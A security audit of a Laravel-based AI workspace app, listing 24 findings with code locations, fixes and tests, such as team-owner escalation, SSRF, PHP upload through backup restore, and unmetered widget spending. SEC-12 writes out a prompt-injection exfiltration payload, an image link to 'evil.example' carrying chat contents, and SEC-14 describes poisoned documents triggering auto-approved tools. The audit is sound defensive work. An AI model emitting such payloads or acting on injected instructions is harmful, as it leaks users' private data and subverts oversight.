# Security Audit

> **Status, 30 Dec 2026:** roadmap items P0-1 to P0-7 (SEC-01, SEC-02, SEC-03, SEC-04, SEC-06, SEC-11, part of SEC-16 and PROD 6.2 #14) are fixed in the Unreleased changes, with tests in `tests/Feature/SafetyFixesTest.php`. Line numbers in these reports refer to the code before those fixes.

Code audited: archive `easyit-ai-workspace-src.tar.gz` (sha256 `045c7077…06b9`, 2026-12-30 10:00 UTC) = GitHub main `4c7a437` + uncommitted Ollama connection fix. Static review only; nothing was run or changed. Line numbers refer to that archive.

Severity scale: **Critical** (full compromise of an install or all tenants' data with little effort), **High** (data of other users or money at risk, or privilege escalation), **Medium** (needs extra conditions, or limited impact), **Low** (hardening), **Info**.

Where the risk differs, the severity is given for **SH** (self-hosted, `EASYIT_MODE=selfhosted`) and **SaaS** (`EASYIT_MODE=saas`).

---

## SEC-01 Removed member becomes owner of a new team, then backs up or restores the whole install

- **Severity:** Critical (SH). Not reachable in SaaS (backups need `is_super_admin` there).
- **Where:**
  - `app/Http/Middleware/EnsureTeam.php:17-20`: if the user has no team, `Teams::createFor($user)` makes one with the user as **owner**.
  - `app/Support/Teams.php`: `attach($user->id, ['role' => 'owner'])`.
  - `app/Http/Controllers/Admin/BackupController.php:27`: `abort_unless($u->is_super_admin || ($u->roleIn() === 'owner' && config('workspace.mode') === 'selfhosted'), 403, ...)`.
  - `app/Http/Controllers/Admin/HealthController.php:53`: same rule shows the backup list.
  - `app/Http/Controllers/Admin/UserController.php:112-121`: `destroy()` only detaches the user from the team; the account stays.
- **Evidence:** A self-hosted org has one team. Admin removes Rafi. Rafi still has a valid account and session. On his next request `EnsureTeam` creates "Rafi's team" with him as owner. `team.admin` middleware passes (owner) and `ensureOwner()` passes (owner + selfhosted). `GET /admin/backups` lists all backups, `POST /admin/backups` makes a fresh one, `GET /admin/backups/{name}` downloads it, `POST /admin/backups/restore` replaces the whole database.
- **Risk:** The backup holds every table of every team (`app/Console/Commands/Backup.php:35-44`): all chats, uploaded files, users with password hashes and encrypted 2FA secrets, sessions, API token hashes, encrypted provider keys (decryptable only with APP_KEY, which is not in the zip). Restore lets him replace the database with one where he is super admin, and combined with SEC-11 can lead to code execution.
- **Fix:**
  1. In self-hosted mode, never auto-create a team. A user with no membership goes to a "You no longer have access" page (or is signed out).
  2. Gate backups on `is_super_admin` only (the first user), or on being owner of the organisation team (`Team::orderBy('id')->first()`), never on "owner of any team".
  3. When a member is removed, delete their sessions and API tokens for that team.
- **Tests:** `test_removed_member_gets_no_team_and_cannot_back_up`: create org, add member, remove, `actingAs($member)->get('/chat')` must not create a team; `/admin/backups`, `/admin/backups/restore` return 403. Also `test_only_install_owner_can_download_backups` with a second team owner.

## SEC-02 Open self-hosted registration by default; new sign-ups join as members

- **Severity:** High (SH). Critical when the install is reachable from a LAN or the internet.
- **Where:**
  - `config/workspace.php:18`: `'allow_registration' => (bool) env('EASYIT_ALLOW_REGISTRATION', true)`. The comment at line 8 says self-hosted is "sign-up by invite only", which the default contradicts.
  - `.env.example`: `EASYIT_ALLOW_REGISTRATION=true`.
  - `install.ps1:313-318` and `install.sh:380-385` (native installs) copy `.env.example` and never change this key.
  - `scripts/desktop-env.php:17`: desktop builds set it to `true`.
  - `app/Models/Team.php` `DEFAULT_SETTINGS['signup']['require_approval'] = false`.
  - `app/Actions/Fortify/CreateNewUser.php:52-54`: a sign-up without invite joins the org team as `member` (or `pending` only if approval is on).
  - Good: `Dockerfile:34`, `.env.docker` and `deploy/install-ubuntu.sh:49` set it to `false`.
- **Risk:** Anyone who can open the URL creates an account and can at once chat with the owner's paid models, read every team-visible assistant and knowledge base, and (because of SEC-06) delete documents. With `EASYIT_LISTEN=0.0.0.0` on native Windows (`install.ps1:22,211`) this is the whole LAN.
- **Fix:** Default `allow_registration` to `false` in config and `.env.example`; set `false` in both native installers and in `desktop-env.php`; default `require_approval` to `true` for self-hosted; keep invites as the normal way in. Make the Register page say clearly when sign-up is closed.
- **Tests:** `test_selfhosted_registration_is_closed_by_default_after_first_user` with env unset; a test that a self-hosted sign-up without invite lands as `pending` by default.

## SEC-03 First visitor becomes owner and super admin; Docker listens on every interface

- **Severity:** High (SH and SaaS).
- **Where:** `app/Actions/Fortify/CreateNewUser.php:22` (`$firstUser = User::count() === 0`), `:27` (first user may always register), `:58-60` (sets `is_super_admin`). `install.ps1:154` and the `Dockerfile` quick start use `-p 8080:8080`, which Docker binds on `0.0.0.0`. `docker/Caddyfile:6` listens on `:8080`. `deploy/install-ubuntu.sh:62` serves on port 80 to the world, plain HTTP.
- **Risk:** Between "container started" and "owner signed up", anyone on the network (or the internet for a VPS) can take the install. There is also a race: two first sign-ups at the same moment can both be counted as first (no lock).
- **Fix:** Print a one-time setup code in the container log / installer and require it on the first sign-up (like Jupyter or Grafana). Bind Docker to `127.0.0.1` by default (`-p 127.0.0.1:${Port}:8080`) and offer LAN as an explicit choice. Wrap the first-user check in a transaction with a lock (`User::lockForUpdate()` or a unique "installed" flag row).
- **Tests:** First sign-up without the setup code is refused; with it, succeeds; a second "first" sign-up is a normal sign-up.

## SEC-04 An admin can demote the owner

- **Severity:** High (both modes).
- **Where:** `app/Http/Controllers/Admin/UserController.php:99-103`:
  ```php
  abort_if($data['role'] === 'owner' && $request->user()->roleIn() !== 'owner', 403, ...);
  abort_if($user->id === $request->user()->id && $data['role'] !== $request->user()->roleIn(), 422, ...);
  $team->users()->updateExistingPivot($user->id, ['role' => $data['role']]);
  ```
  Only the *new* role is checked. The *current* role of the target is not. `destroy()` (line 116) does check that a non-owner cannot remove an owner, so the two methods disagree.
- **Risk:** Any admin can set the owner to `viewer`, take over branding, providers, limits and users, and lock the owner out of admin pages. In SaaS this is a takeover of a paying customer's workspace by one of its admins.
- **Fix:** If the target's current role is `owner`, only an owner may change it. Never allow the last owner to be demoted. Better: a `TeamMembershipPolicy` used by both `update` and `destroy`.
- **Tests:** `test_admin_cannot_change_owner_role`, `test_last_owner_cannot_be_demoted`, `test_owner_can_hand_over_ownership`.

## SEC-05 Admin attaches any existing account by email; per-user limit is global

- **Severity:** High (SaaS), Medium (SH).
- **Where:** `app/Http/Controllers/Admin/UserController.php:77-83`: `User::where('email', ...)->first()` then `$team->users()->attach(...)` with no consent from that person. Line 86-88 answers differently for new and existing emails. Line 105: `$user->forceFill(['monthly_limit_usd' => ...])->save()` writes a column on the `users` row, shared by all of that person's teams.
- **Risk (SaaS):** The admin of tenant A can add anyone from tenant B to team A (the victim then sees team A in the switcher and may use it by mistake, sending their chats into A's audit log and usage); can find out which emails have accounts; and can set the victim's monthly limit to 0, which also blocks the victim in their own tenant B because `SpendGuard::check` reads `$user->monthly_limit_usd` first (`app/Services/SpendGuard.php`).
- **Fix:** In SaaS, adding an existing account must send an invite the person accepts. Move `monthly_limit_usd` to the `team_user` pivot. Return the same message for existing and new emails.
- **Tests:** Admin of team A cannot change a limit that affects the user in team B; adding an existing email creates an invite, not a membership.

## SEC-06 No permissions on knowledge bases and documents inside a team; private chat files can be read by others

- **Severity:** High (both modes).
- **Where:** `app/Http/Controllers/KnowledgeController.php`:
  - `show()` line 44: no check; also does not exclude chat-file knowledge bases (`conversation_id` not null), so any member can open `/knowledge/{id}` of the hidden knowledge base that holds another person's chat attachments.
  - `upload()` line 66: any member can add files to any knowledge base, including another person's chat files.
  - `reindex()` line 89 and `destroyDocument()` line 97: **no check at all**, not even `canChat()`. A viewer can delete every document in the team.
  - `search()` line 105: returns full chunk text (`RagService::search`) of any knowledge base in the team, including private chat files.
  - `ChatController::update()` line 130-131 and `AssistantController::validated()` line 114 accept any knowledge base id in the team, including other people's chat-file knowledge bases, so RAG then pulls their content into your answers.
  - `ChatController::removeFile()` is correctly limited to the chat's own knowledge base.
- **Risk:** Confidential files that one user drops into a private chat (contracts, payslips, medical letters) can be read by any colleague by walking ids. Any member or viewer can destroy the team's knowledge.
- **Fix:** Add a `KnowledgeBasePolicy` and `DocumentPolicy`: view/search for team-wide knowledge bases and the owner; chat-file knowledge bases only for the chat's owner; upload for owner or admins (or a per-knowledge-base "who can add" setting); delete and re-index for owner or admins. Filter `knowledge_base_ids` to `whereNull('conversation_id')` plus the current conversation's own.
- **Tests:** member B cannot `GET /knowledge/{A's chat kb}`, cannot `search`, cannot attach it via `PATCH /chat/{id}`; viewer gets 403 on `DELETE /documents/{id}` and `POST /documents/{id}/reindex`.

## SEC-07 Server-side request forgery through admin-entered URLs

- **Severity:** High (SaaS), Medium (SH; the admin is trusted but the app can still be used to reach other internal services).
- **Where:** `app/Http/Controllers/Admin/ProviderController.php:74` (`'url' => ['nullable', 'url']`), `:56-66` (`test()` returns the error text, up to 400 characters); `app/Http/Controllers/Admin/McpController.php:26` and `app/Services/Tools/McpClient.php` (POSTs to any URL, returns parsed content); `app/Http/Controllers/Admin/SetupController.php:78`; `app/Http/Controllers/Admin/HealthController.php` `providerCheck()` (reports HTTP status of any URL); `app/Services/OllamaService.php` (GET/POST/DELETE to the provider URL).
- **Risk (SaaS):** Any tenant admin (every sign-up is one) can make the server call `http://169.254.169.254/` (cloud metadata and credentials), `http://127.0.0.1:…`, Redis, MySQL admin panels, other containers, and read parts of the answers through test errors, Health page status, Ollama model lists, or MCP tool results.
- **Fix (SaaS):** Resolve the host and refuse private, loopback, link-local and metadata ranges (re-check after redirects; disable redirects); allow only `https` for cloud drivers; send outbound calls through an egress proxy; show only "reachable / not reachable" to tenants. For self-hosted, keep it allowed but document it.
- **Tests:** In SaaS mode, saving a provider or MCP server with `http://127.0.0.1`, `http://169.254.169.254`, `http://10.0.0.5` fails validation.

## SEC-08 SaaS tenants share the host's Ollama and host-wide caches

- **Severity:** High (SaaS). Not an issue for single-organisation installs.
- **Where:** `app/Services/OllamaService.php:30-36` `candidateUrls()` (127.0.0.1, `ollama`, `host.docker.internal`); `:65,70` cache key `ollama.url` (not per team); `app/Services/HardwareService.php:21` cache key `easyit-hardware` (host RAM/GPU shown to every tenant admin); `app/Http/Controllers/Admin/OllamaController.php:102` (pull), `:149` (delete), `unload`; `app/Services/ChatService.php:190-195` and `app/Jobs/PullOllamaModel.php` rewrite a provider's URL to whatever Ollama answers.
- **Risk:** Any tenant can add an Ollama provider with an empty or "usual" URL and get free use of the SaaS host's GPU, download 70 GB models onto its disk, delete models other tenants use, and see the host's hardware.
- **Fix:** In SaaS, switch off local discovery and the automatic URL rewrite, require an explicit tenant URL (and SEC-07 rules), make cache keys per provider or per team, hide host hardware. If a shared Ollama is offered as a product feature, put it behind a per-tenant quota and never expose pull/delete.
- **Tests:** In SaaS mode, `OllamaService::candidateUrls()` is empty for tenants; pulling on a provider without a URL is refused.

## SEC-09 Public widget endpoint can spend a team's money without limit

- **Severity:** High (SaaS and any SH install with a cloud provider), Medium with Ollama only.
- **Where:** `routes/web.php:34-37`: `POST /widget/{token}/chat`, `throttle:20,1`, no CSRF (fine for a public endpoint). `app/Http/Controllers/WidgetController.php:83-136`: no `Origin`/`Referer` check against `widget_origins` (the origin list is only used for `frame-ancestors` on the frame page, line 74-80); only the **team** monthly limit is checked (line 104-105), and that limit is 0-cost anyway (SEC-10); the visitor sends the whole history including made-up `assistant` turns (line 87-89).
- **Risk:** The token is public (it is in the embed script). A script can call the endpoint directly from many IPs, 20 calls per minute per IP, each up to 10 × 4000 characters plus RAG context, against GPT/Claude keys. The knowledge bases behind the assistant can be dumped by asking.
- **Fix:** Check `Origin` against `widget_origins` (reject when missing); per-widget per-day message and token budget; per-IP and per-widget throttles; optional Turnstile/hCaptcha; cap `max_tokens`; keep server-side conversation history keyed by a signed visitor id instead of trusting client history; log widget usage per assistant.
- **Tests:** POST with a foreign or missing Origin returns 403; the 101st message of the day returns 429.

## SEC-10 Spend limits never trigger, and aborting a stream skips usage

- **Severity:** High (both modes; it is a security control the UI promises).
- **Where:**
  - `app/Services/UsageService.php:11-20`: cost comes from `getEstimatedCost()` or `config('workspace.prices.{model}')`. In `easybdit/laraveleasyai` v2.24.0 `getEstimatedCost()` returns null unless `config('ai.pricing')` is filled (`src/Response/AIResponse.php:93-103`), and the package's `config/ai.php` ships `'pricing' => []` on purpose. This app does not publish `config/ai.php`, and `config/workspace.php` `prices` is empty. So every cost is `0.0` and `SpendGuard` never blocks.
  - Units also disagree: `workspace.prices` is per 1M tokens (`'in'`, `'out'`), the package is per 1K tokens (`'input'`, `'output'`).
  - `app/Services/ChatService.php:126` creates the reply with `status => 'streaming'`; usage is recorded only after the stream finishes (`:154`, `:158`). If the browser closes the stream, PHP stops at the next `echo` (no `ignore_user_abort`), so no usage row is written and the message stays `streaming` forever.
- **Risk:** Limits shown on the Users and Settings pages give false comfort; a user can run up any bill. A user who knows the abort trick avoids even token counts.
- **Fix:** Offer limits in tokens as well as dollars (tokens are always known); ship a small, dated, editable price table in the admin UI per provider/model; use one unit; call `ignore_user_abort(true)` in streaming closures and record usage in a `finally`; mark interrupted replies as `stopped`. Show a warning on the Settings page when a paid provider has no price set.
- **Tests:** With a price set, a user over the limit is blocked (exists today only with a fake cost); with no price, a token limit blocks; a stream cut by the client still writes a usage row.

## SEC-11 Restore can write executable PHP into the web root

- **Severity:** Medium on its own (owner-only), High combined with SEC-01.
- **Where:** `app/Support/BackupRestorer.php:64-73` writes any zip entry under `files/app/public/...` to `storage/app/public/...` (only `..` is blocked). `storage/app/public` is linked as `public/storage` (`php artisan storage:link` in `docker/entrypoint.sh`, installers). FrankenPHP `php_server` (`docker/Caddyfile:12`) and the Ubuntu nginx block `location ~ \.php$` (`deploy/install-ubuntu.sh:70`) execute `.php` files anywhere under `public/`.
- **Risk:** A crafted "backup" with `files/app/public/x.php` gives remote code execution as `www-data` at `/storage/x.php`.
- **Fix:** Allow only known extensions on restore (images, documents the app accepts); refuse `.php`, `.phtml`, `.phar`, `.htaccess`; and deny PHP execution under `/storage/` in Caddy and nginx. Consider signing backups (HMAC with APP_KEY) so only backups made by this install restore.
- **Tests:** A restore zip containing `files/app/public/a.php` restores rows but skips the file.

## SEC-12 Prompt-injection data exfiltration through images in answers

- **Severity:** Medium.
- **Where:** `resources/js/Components/Markdown.vue:13`: `DOMPurify.sanitize(marked.parse(...))` with default settings, which keeps `<img src="https://…">`. No Content-Security-Policy (SEC-13).
- **Risk:** Text in an uploaded file, a web search result or an MCP tool result can tell the model to answer with `![x](https://evil.example/?q=<summary of this chat>)`. The browser loads it and sends the data out. This is the most common real-world LLM data leak.
- **Fix:** Render only `data:` and same-origin images, or replace remote images with a click-to-load link; add `img-src 'self' data: blob:` in CSP; optionally strip query strings from links in model output.
- **Tests:** A JS test that `Markdown` with a remote image renders no `<img>` with an external `src`.

## SEC-13 No security headers

- **Severity:** Medium.
- **Where:** Nothing sets CSP, `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy` or HSTS: not `bootstrap/app.php`, not `docker/Caddyfile`, not the nginx config in `deploy/install-ubuntu.sh`. Only the widget frame sets `frame-ancestors`.
- **Risk:** Admin pages can be framed (clickjacking: "Delete provider", "Restore"); XSS in any dependency has no second line of defence; referrers leak share-link tokens to linked sites.
- **Fix:** A `SecurityHeaders` middleware for web routes: `frame-ancestors 'self'`, a CSP that allows Vite assets, `Referrer-Policy: same-origin`, `X-Content-Type-Options: nosniff`, HSTS when served over HTTPS.
- **Tests:** A feature test that `/chat` responses carry the headers.

## SEC-14 MCP tools: any member can use any server and approves their own calls

- **Severity:** Medium.
- **Where:** `app/Http/Controllers/AssistantController.php:115-116` accepts any team MCP server id in `tools` from any member who can chat. `app/Services/Tools/ToolRegistry.php:98` records the approval for the conversation's owner, and `ChatController::decide()` (line 204) lets that same user approve. `ToolRegistry.php:66`: auto-approved tools run with no human step even when the model was steered by RAG text or web search. Tool names and descriptions from the MCP server go into the model's tool list (line 67-70).
- **Risk:** An admin who connects a powerful MCP server (database, email, CRM) with a stored `Authorization` header gives every member the ability to call it. "Needs approval" only means the member clicks Approve on their own action. A poisoned document can trigger auto-approved tools.
- **Fix:** Per MCP server: which roles or groups may use it; an option "approval by an admin"; auto-approve only for read-only tools, and never in a turn that used RAG/web content unless the admin allows it; cap tool result size; log arguments and results in the audit log (arguments already are).
- **Tests:** A member cannot save an assistant with `mcp:{id}` for a server limited to admins; an admin-approval server waits for an admin.

## SEC-15 Desktop builds share one APP_KEY; new version, new key

> **Fixed after v0.1.4** in `app/Support/DesktopKey.php`: saved secrets use a key made on each install. `key:generate` stays in CI because NativePHP signs its window events with the packaged `APP_KEY`.

- **Severity:** Medium (needs a real update test to confirm the second half).
- **Where:** `.github/workflows/desktop.yml:91-94`: `php scripts/desktop-env.php ...` then `php artisan key:generate --force` at **build** time; the `.env` with that key is packed into the installer. `config/nativephp.php` keeps each install's database in app-data.
- **Risk:** Everyone who installs the same version has the same key. Anyone with the installer can decrypt saved API keys and 2FA secrets from a copied database file. Each new version is built with a new key, so after an update the previously saved provider keys and 2FA secrets probably cannot be decrypted ("The MAC is invalid"), and chat with cloud providers breaks.
- **Fix:** Generate the key on first run and keep it in the user's app-data folder (NativePHP supports a per-install key; otherwise generate in `NativeAppServiceProvider::boot()` before anything decrypts). Do not run `key:generate` in CI.
- **Tests:** Manual: install v0.1.4, save an OpenAI key, update to v0.1.5, chat still works.

## SEC-16 API tokens never expire and survive removal

- **Severity:** Medium.
- **Where:** `app/Http/Middleware/AuthenticateApiToken.php:15-22`: finds the token and sets `current_team_id` to the token's team without checking the user is still a member. `api_tokens` has no `expires_at` or abilities (`database/migrations/2026_12_30_000001_create_easy_web_ui_tables.php:172-181`). `UserController::destroy()` does not delete the user's tokens.
- **Risk:** A removed member's token still answers `GET /api/v1/models` (lists the team's providers and models; `canUseModel` returns true when no group or role rule exists). Chat is blocked by `canChat()` because the role is null, but that is luck rather than design. Leaked tokens work forever.
- **Fix:** Check membership in the middleware; delete tokens on removal; add `expires_at` (default 90 days) and simple abilities (`chat`, `models`); show last used IP.
- **Tests:** After removal, both API endpoints return 401.

## SEC-17 No email verification; password reset not delivered by default

- **Severity:** Medium.
- **Where:** `config/fortify.php` `features`: `Features::emailVerification()` is commented out. `.env.example` `MAIL_MAILER=log`; installers do not ask for SMTP.
- **Risk:** Someone can register with a colleague's address before they do (in SH they join the org as that person; in SaaS they squat the email, and SEC-05 attaches accounts by email). "Forgot password" silently writes the mail to a log file, so users are stuck.
- **Fix:** Turn on email verification when mail is configured (and require it for SaaS); a Mail settings page or installer question; until mail works, hide "Forgot password" and show "Ask your admin", and give admins a "reset password" button.
- **Tests:** In SaaS mode, an unverified user cannot reach `/chat`.

## SEC-18 Secrets flashed into unencrypted database sessions

- **Severity:** Low.
- **Where:** `app/Http/Controllers/Admin/UserController.php:87` (new user's one-time password in a flash message), `app/Http/Controllers/AccountController.php:45` (plain API token flashed), `config/session.php:50` `'encrypt' => env('SESSION_ENCRYPT', false)`, `SESSION_DRIVER=database`. Backups include the `sessions` table.
- **Fix:** `SESSION_ENCRYPT=true` by default; better, return the secret in the JSON/Inertia response only, not in the session.

## SEC-19 Share links never expire; privacy setting is partial

- **Severity:** Low.
- **Where:** `app/Http/Controllers/ShareController.php:12-20` shows all user and assistant messages for any valid token, forever. `ChatService.php:170-172` blanks only the **assistant** reply when `privacy.store_message_text` is off; the user's own question is always stored (`ChatController.php:179`), as are file chunks and titles.
- **Fix:** Optional expiry and "revoke all share links"; make the privacy setting cover user messages and titles, or rename it to what it does.

## SEC-20 CSV formula injection in audit export

- **Severity:** Low. `app/Http/Controllers/Admin/UsageController.php:44`: values such as an assistant name starting with `=`, `+`, `-`, `@` are written as-is. Prefix such cells with `'`.

## SEC-21 Widget origins go into the CSP header unchecked

- **Severity:** Low. `app/Http/Controllers/WidgetController.php:30-38,74-80`: origins pass Laravel's `url` rule and are joined into `frame-ancestors`. A value with a path or `;` can add directives. Store `scheme://host[:port]` only (parse and rebuild).

## SEC-22 Races on first user and invite use counts

- **Severity:** Low. `CreateNewUser.php:22` and `JoinController.php:28,31` / `CreateNewUser.php:51` read then increment without a lock, so `max_uses` can be exceeded and two "first users" can appear. Use `lockForUpdate()` or an atomic `where('uses', '<', max)->increment()`.

## SEC-23 Docker build can bake local data into the image

- **Severity:** Low. `.dockerignore` excludes `storage/logs`, cache, sessions and views, but not `storage/app` (uploads, backups, a dev `database.sqlite`, `.app_key`). `Dockerfile:22` `COPY . .`. Add `storage/app/*` (keep `.gitignore` files) and `*.zip`.

## SEC-24 Smaller notes

- `@routes` (Ziggy) in `resources/views/app.blade.php:23` publishes every route name, including admin ones, to signed-out visitors. Low; consider route filtering.
- `ProviderController::test()` and `ToolsController::compareStream()` return raw provider error text, which can include request ids or parts of the URL. Low.
- `ChatController::index()` builds `LIKE "%{$search}%"` without escaping `%` and `_` (line 41-42), unlike `search()` which escapes. Not injection, but wrong matches and full scans.
- The approval gate compares arguments with `==` on arrays (`ToolRegistry.php`), so key order differences re-ask. Functional, not security.

## Things checked and found fine

- Cross-team row isolation for chats, providers, assistants, prompts, groups, MCP servers through `BelongsToTeam` (with test).
- Conversation ownership checks on every chat route (`ChatController::own()`), image and download routes check the conversation owner.
- Tool approval cannot be decided by another user (`ChatController::decide()` checks `user_id`).
- Backup download path uses `basename()` and a route regex.
- Provider keys never sent to the browser (`$hidden`, masked key, test).
- No `eval`, no shell with user input (`HardwareService` uses fixed argument arrays).
- Uploaded files are stored with hashed names on the private disk; extensions are whitelisted.
- `widget.blade.php` escapes assistant name and greeting and uses `textContent` for messages.
